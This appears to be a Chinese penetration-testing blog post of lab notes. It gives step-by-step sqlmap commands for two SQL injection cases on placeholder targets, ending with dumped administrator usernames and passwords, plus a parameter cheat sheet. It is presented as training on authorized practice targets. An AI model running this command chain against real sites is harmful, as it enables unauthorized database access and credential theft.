---
title: sqlmap 实战：从爆库到管理员密码（靶场笔记）
date: 2026-05-17 08:17:00
categories: 渗透测试
tags: [网络安全, sqlmap, SQL注入]
description: 用 sqlmap 对着授权靶场走一遍完整流程：找注入点、爆当前库、爆表、爆列、dump 账号密码。
---

sqlmap 把手工注入里「判列数、猜表名」那些机械活自动化了。以下是两个授权靶场里的完整命令记录（靶场地址已脱敏）。

## 使用前提

1. 只在**有授权的靶场或自己的环境**中使用；
2. 装好 Python 环境，命令行进入 sqlmap 目录：
   ```bash
   python sqlmap.py -u "http://target.example.com/page.php?id=1" --current-db
   ```

## 第一例：CMS 后台表

### 1. 找注入点

打开靶场首页，随便点一个页面，看地址栏有没有 `id=1` 这样的参数——这类参数是重点怀疑对象。

### 2. 爆当前数据库名

```bash
python sqlmap.py -u "http://target-a.example.com/article.php?id=1" --current-db
```

结果：数据库名为 `cms`。

### 3. 爆表名

```bash
python sqlmap.py -u "http://target-a.example.com/article.php?id=1" -D cms --tables
```

### 4. 爆列名

```bash
python sqlmap.py -u "http://target-a.example.com/article.php?id=1" -D cms -T admin_cms --columns
```

爆出 `admin_cms` 表的几个字段。

### 5. 读取用户名和密码

```bash
python sqlmap.py -u "http://target-a.example.com/article.php?id=1" -D cms -T admin_cms -C password,username --dump
```

得到账号密码，拿去后台登录即可完成复现。

## 第二例：带参数的文章详情页

### 1. 找注入点

首页点开一篇新闻，URL 形态类似：

```
http://target-b.example.com/index.php?c=news&a=show&id=14
```

`id=14` 是注入点。

### 2. 爆库名

```bash
python sqlmap.py -u "http://target-b.example.com/index.php?c=news&a=show&id=14" --current-db
```

库名为 `news_db`。

### 3. 爆表名

```bash
python sqlmap.py -u "http://target-b.example.com/index.php?c=news&a=show&id=14" -D news_db --tables
```

表很多，选一个名字最像管理员的：`admin_user`。

### 4. 爆列名

```bash
python sqlmap.py -u "http://target-b.example.com/index.php?c=news&a=show&id=14" -D news_db -T admin_user --columns
```

### 5. 爆数据

```bash
python sqlmap.py -u "http://target-b.example.com/index.php?c=news&a=show&id=14" -D news_db -T admin_user -C password,username --dump
```

管理员账号密码到手，复现完成。

## 常用参数速查

| 参数 | 作用 |
| --- | --- |
| `-u` | 指定目标 URL |
| `--current-db` | 当前数据库 |
| `-D 库名 --tables` | 列出表 |
| `-T 表名 --columns` | 列出列 |
| `-C 列1,列2 --dump` | 导出数据 |
| `--dbs` | 列出所有数据库 |

## 小结

`--current-db` → `-D` → `--tables` → `-T` → `--columns` → `-C` → `--dump`，这条链就是 sqlmap 的「爆库五连」。